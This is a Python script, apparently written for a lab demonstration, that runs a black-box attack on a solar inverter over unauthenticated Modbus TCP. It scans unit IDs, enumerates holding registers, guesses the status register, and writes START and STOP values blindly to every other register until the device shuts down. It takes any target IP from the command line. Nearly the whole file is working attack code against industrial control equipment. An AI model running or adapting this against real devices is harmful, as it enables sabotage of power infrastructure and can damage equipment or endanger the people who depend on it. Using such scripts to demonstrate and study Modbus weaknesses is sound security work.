import time
import sys
from pymodbus.client import ModbusTcpClient

# --- Attacker Configuration ---
# Target details (attacker would find this via network scanning, e.g., Nmap)
INVERTER_IP = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
INVERTER_PORT = 502

# Attack parameters
UNIT_ID_SCAN_RANGE = range(0, 5)  # Range of Unit IDs to check
REGISTER_SCAN_RANGE = range(0, 50) # Range of Holding Registers to scan
STOP_COMMAND = 0  # Common command value for 'STOP' or 'OFF'
START_COMMAND = 1  # Common command value for 'START' or 'ON'
STATUS_MAP = {0: "OFF", 1: "STARTING", 2: "RUNNING", 3: "FAULT"}

def find_unit_id(client):
    """
    Phase 1: Find a valid Modbus Unit ID by probing a range of addresses.
    An attacker doesn't know the Unit ID beforehand.
    """
    print("[ATTACK PHASE 1: UNIT ID DISCOVERY]")
    for unit_id in UNIT_ID_SCAN_RANGE:
        print(f"  -> Probing Unit ID: {unit_id}...")
        # Try reading a common register (like address 0) to see if we get a valid response
        try:
            rr = client.read_holding_registers(address=0, count=1, device_id=unit_id)
            if not rr.isError():
                print(f"  [SUCCESS] Found active Unit ID: {unit_id}\n")
                return unit_id
        except Exception as e:
            print(f"  -> Error probing Unit ID {unit_id}: {e}")
            continue
    print("  [FAIL] No active Unit ID found in the specified range.\n")
    return None


def find_registers(client, unit_id):
    """
    Phase 2: Enumerate holding registers to find which ones are active.
    An attacker needs to map out the device's registers.
    """
    print("[ATTACK PHASE 2: REGISTER ENUMERATION]")
    readable_registers = []
    for addr in REGISTER_SCAN_RANGE:
        try:
            rr = client.read_holding_registers(address=addr, count=1, device_id=unit_id)
            if not rr.isError():
                value = rr.registers[0]
                print(f"  -> Found readable register at address {addr} | Current Value: {value}")
                readable_registers.append((addr, value))
        except Exception as e:
            continue
    print(f"  [SUCCESS] Found {len(readable_registers)} readable registers.\n")
    return readable_registers


def identify_status_register(client, unit_id, readable_registers):
    """
    Phase 3a: Identify the status register by looking for values that match known status codes.
    """
    print("[ATTACK PHASE 3a: STATUS REGISTER IDENTIFICATION]")
    
    potential_status_registers = []
    
    for addr, value in readable_registers:
        # Status registers typically have low integer values (0-3 for OFF, STARTING, RUNNING, FAULT)
        if value in STATUS_MAP:
            potential_status_registers.append((addr, value))
            print(f"  -> Potential STATUS register at address {addr}: {STATUS_MAP.get(value, 'UNKNOWN')}")
    
    if not potential_status_registers:
        print("  [WARN] No obvious status register found. Will attempt blind attack.\n")
        return None, None
    
    # Return the first potential status register found
    status_addr, status_value = potential_status_registers[0]
    print(f"  [SUCCESS] Using register {status_addr} as STATUS register (Current: {STATUS_MAP.get(status_value, 'UNKNOWN')})\n")
    return status_addr, status_value


def monitor_status_change(client, unit_id, status_addr, expected_change_to, timeout=5):
    """
    Monitor the status register for a change to the expected value.
    Returns True if the change was detected, False otherwise.
    """
    start_time = time.time()
    while time.time() - start_time < timeout:
        try:
            rr = client.read_holding_registers(address=status_addr, count=1, device_id=unit_id)
            if not rr.isError():
                current_status = rr.registers[0]
                if current_status == expected_change_to:
                    return True, current_status
        except Exception:
            pass
        time.sleep(0.5)
    
    # Final check
    try:
        rr = client.read_holding_registers(address=status_addr, count=1, device_id=unit_id)
        if not rr.isError():
            return False, rr.registers[0]
    except Exception:
        pass
    
    return False, None


def find_control_register_and_attack(client, unit_id, readable_registers, status_addr, initial_status):
    """
    Phase 3b & 4: Find the control register and execute the attack.
    This simulates the core of the black-box attack logic.
    """
    print("[ATTACK PHASE 3b & 4: CONTROL REGISTER DISCOVERY & ATTACK EXECUTION]")
    
    # Check if inverter is already OFF
    if initial_status == 0:
        print("  -> Inverter is already OFF.")
        print("  -> Attempting to START the inverter first to demonstrate attack capability...\n")
        
        # Try to find the control register by attempting to START
        for addr, value in readable_registers:
            if addr == status_addr:
                continue
            
            print(f"    -> Testing register {addr} with START command ({START_COMMAND})...")
            try:
                wr = client.write_register(addr, START_COMMAND, device_id=unit_id)
                if wr.isError():
                    continue
                
                # Check if status changed to STARTING or RUNNING
                changed, new_status = monitor_status_change(client, unit_id, status_addr, 1, timeout=4)
                if changed or (new_status and new_status in [1, 2]):
                    print(f"  [SUCCESS] Found CONTROL register at address: {addr}")
                    print(f"  -> Inverter status changed to: {STATUS_MAP.get(new_status, 'UNKNOWN')}")
                    print(f"  -> Waiting for inverter to fully start...")
                    time.sleep(3)
                    
                    # Update initial status for the stop attack
                    rr = client.read_holding_registers(address=status_addr, count=1, device_id=unit_id)
                    if not rr.isError():
                        initial_status = rr.registers[0]
                        print(f"  -> Current status: {STATUS_MAP.get(initial_status, 'UNKNOWN')}\n")
                    
                    # Now perform the actual attack (STOP)
                    return execute_stop_attack(client, unit_id, addr, status_addr, initial_status)
            except Exception as e:
                print(f"    -> Error testing register {addr}: {e}")
                continue
        
        print("  [FAIL] Could not start the inverter to demonstrate attack.\n")
        return False
    
    # If inverter is running, directly attempt to stop it
    print(f"  -> Inverter is currently {STATUS_MAP.get(initial_status, 'UNKNOWN')}")
    print(f"  -> Attempting to find control register by writing STOP command ({STOP_COMMAND})...\n")
    
    for addr, value in readable_registers:
        # Don't try to write to the status register itself
        if addr == status_addr:
            continue
        
        print(f"    -> Testing register {addr}...")
        try:
            wr = client.write_register(addr, STOP_COMMAND, device_id=unit_id)
            if wr.isError():
                continue
            
            # Monitor for status change to OFF (0)
            changed, new_status = monitor_status_change(client, unit_id, status_addr, 0, timeout=3)
            
            if changed:
                print(f"\n  [SUCCESS] Found CONTROL register at address: {addr}")
                print(f"  -> Inverter status changed to: {STATUS_MAP.get(new_status, 'UNKNOWN')}")
                print(f"  -> ATTACK SUCCESSFUL: Inverter forced to STOP!\n")
                return True
            
        except Exception as e:
            print(f"    -> Error testing register {addr}: {e}")
            continue
    
    print("\n  [FAIL] Wrote to all registers but failed to change the inverter status to OFF.\n")
    return False


def execute_stop_attack(client, unit_id, control_addr, status_addr, current_status):
    """
    Execute the STOP attack on a known control register.
    """
    print(f"[ATTACK PHASE 4: EXECUTING STOP ATTACK ON CONTROL REGISTER {control_addr}]")
    print(f"  -> Current inverter status: {STATUS_MAP.get(current_status, 'UNKNOWN')}")
    print(f"  -> Sending STOP command ({STOP_COMMAND}) to control register {control_addr}...")
    
    try:
        wr = client.write_register(control_addr, STOP_COMMAND, device_id=unit_id)
        if wr.isError():
            print(f"  [FAIL] Failed to write STOP command: {wr}")
            return False
        
        # Monitor for status change
        changed, new_status = monitor_status_change(client, unit_id, status_addr, 0, timeout=3)
        
        if changed:
            print(f"  [SUCCESS] Inverter status changed to: {STATUS_MAP.get(new_status, 'UNKNOWN')}")
            print(f"  -> ATTACK SUCCESSFUL: Inverter forced to STOP!\n")
            return True
        else:
            print(f"  [FAIL] Inverter status did not change. Current status: {STATUS_MAP.get(new_status, 'UNKNOWN')}\n")
            return False
            
    except Exception as e:
        print(f"  [FAIL] Error executing STOP attack: {e}\n")
        return False


def simulate_blackbox_attack():
    """
    Orchestrates a realistic, multi-phase black-box attack on a Modbus device.
    """
    print("=" * 70)
    print("MODBUS TCP BLACK-BOX ATTACK SIMULATION")
    print("=" * 70)
    print(f"Target: {INVERTER_IP}:{INVERTER_PORT}")
    print("=" * 70)
    print()
    
    client = ModbusTcpClient(INVERTER_IP, port=INVERTER_PORT)
    try:
        print(f"[*] Attempting connection to target {INVERTER_IP}:{INVERTER_PORT}...")
        if not client.connect():
            print("[!] Connection failed. Is the inverter.py script running?\n")
            return
        print("[+] Connection established!\n")
        
        # Phase 1: Find Unit ID
        unit_id = find_unit_id(client)
        if unit_id is None:
            print("[!] Attack aborted: No valid Unit ID found.\n")
            return
        
        # Phase 2: Find readable registers
        readable_registers = find_registers(client, unit_id)
        if not readable_registers:
            print("[!] Attack aborted: No readable registers found.\n")
            return
        
        # Phase 3a: Identify status register
        status_addr, initial_status = identify_status_register(client, unit_id, readable_registers)
        
        if status_addr is None:
            print("[!] Could not identify status register. Attack reliability reduced.\n")
            return
        
        # Phase 3b & 4: Find control register and execute attack
        attack_successful = find_control_register_and_attack(
            client, unit_id, readable_registers, status_addr, initial_status
        )
        
        print("=" * 70)
        if attack_successful:
            print(">>> ATTACK RESULT: SUCCESS")
            print(">>> The inverter was successfully compromised and forced to STOP.")
            print(">>> This demonstrates the critical vulnerability in unsecured Modbus TCP.")
        else:
            print(">>> ATTACK RESULT: FAILED")
            print(">>> The attack was unable to manipulate the inverter.")
        print("=" * 70)
        
    except Exception as e:
        print(f"\n[!] An unexpected error occurred: {e}")
        import traceback
        traceback.print_exc()
    finally:
        if client.is_socket_open():
            client.close()
            print("\n[*] Connection closed.")


if __name__ == "__main__":
    simulate_blackbox_attack()